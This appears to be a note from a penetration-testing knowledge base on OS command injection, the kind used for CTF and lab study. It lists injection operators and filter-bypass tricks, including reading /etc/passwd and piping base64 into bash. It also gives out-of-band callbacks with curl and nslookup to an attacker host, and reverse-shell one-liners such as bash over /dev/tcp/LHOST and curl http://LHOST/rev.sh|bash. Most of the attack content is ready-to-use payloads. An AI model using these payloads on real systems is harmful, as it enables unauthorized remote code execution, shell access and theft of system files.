---
tags: [web]
---
# OS Command Injection

> The app passes your input to a shell. You append your own commands → direct RCE, often the fastest foothold.
> Related: [[Web MOC]] · [[Reverse and Bind Shells]] · [[Local and Remote File Inclusion]]

## The mechanism
The app runs a system command built from your input:
```php
system("ping -c 1 " . $_GET['host']);      // ?host=8.8.8.8
```
Send `?host=8.8.8.8; id` → the shell runs `ping -c 1 8.8.8.8; id`. You've injected a second command. Any feature
that "runs" something — ping/traceroute tools, DNS lookup, PDF/image converters, "test connection", backups —
is a candidate.

## Injection operators (try each)
```
; id            command separator
&& id           run if previous succeeded
| id            pipe (your cmd's output shown)
& id            background / separator
`id`            backticks (command substitution)
$(id)           command substitution
%0a id          newline (URL-encoded) — bypasses some filters
\n id
```
Test with something that proves execution: `; id`, `; whoami`, or a **ping/DNS callback** for blind cases:
```
; ping -c1 <LHOST>        # watch: sudo tcpdump -i tun0 icmp
; nslookup <unique>.<yourdomain>
; curl http://LHOST/hit
```

## Blind command injection
No output returned? Confirm via out-of-band signals:
- **Time**: `; sleep 5` → response hangs 5s = injectable.
- **Network callback**: ping/curl/nslookup back to you (tcpdump / `python3 -m http.server`).
- **File write**: `; id > /var/www/html/o.txt` then read `o.txt`.

## Filter bypasses
| Filter | Bypass |
|---|---|
| Spaces blocked | `${IFS}`, `<`, `{cat,/etc/passwd}`, `%09` (tab) |
| Keyword `cat` blocked | `c""at`, `c\at`, `/bin/c?t`, `tac`, `head`, `rev` |
| Slashes blocked | `${PATH:0:1}` = `/`, or use `$IFS` tricks |
| Quotes/encoding | Base64: `echo <b64>|base64 -d|bash` |
| Only certain chars | Wildcards `/???/??t /???/p??swd`, brace expansion |

## Straight to a shell
Once you have injection, go for a reverse shell (URL-encode special chars in the request):
```
; bash -c 'bash -i >& /dev/tcp/LHOST/443 0>&1'
; python3 -c 'import socket,subprocess,os;...'          # → [[Reverse Shell Cheatsheet]]
; curl http://LHOST/rev.sh|bash
```
Start `nc -lvnp 443` first. → [[Reverse and Bind Shells]] · [[Shell Upgrade and TTY]]

## Related: argument / template injection
- If it's not a shell but a template engine reflecting math (`{{7*7}}=49`) → that's **SSTI**, not command
  injection. → [[Server-Side Template Injection]]
- If input goes into a file *path* not a command → likely **LFI/traversal**. → [[Local and Remote File Inclusion]]

## Pitfalls  #rabbit-hole
- Not URL-encoding special chars (`;`, `&`, space, `|`) in the request → injection silently fails.
- Assuming no injection because output isn't shown — test blind (time/callback).
- Windows target uses `&`, `|`, `&&` too, but commands differ (`whoami`, `powershell -e ...`).
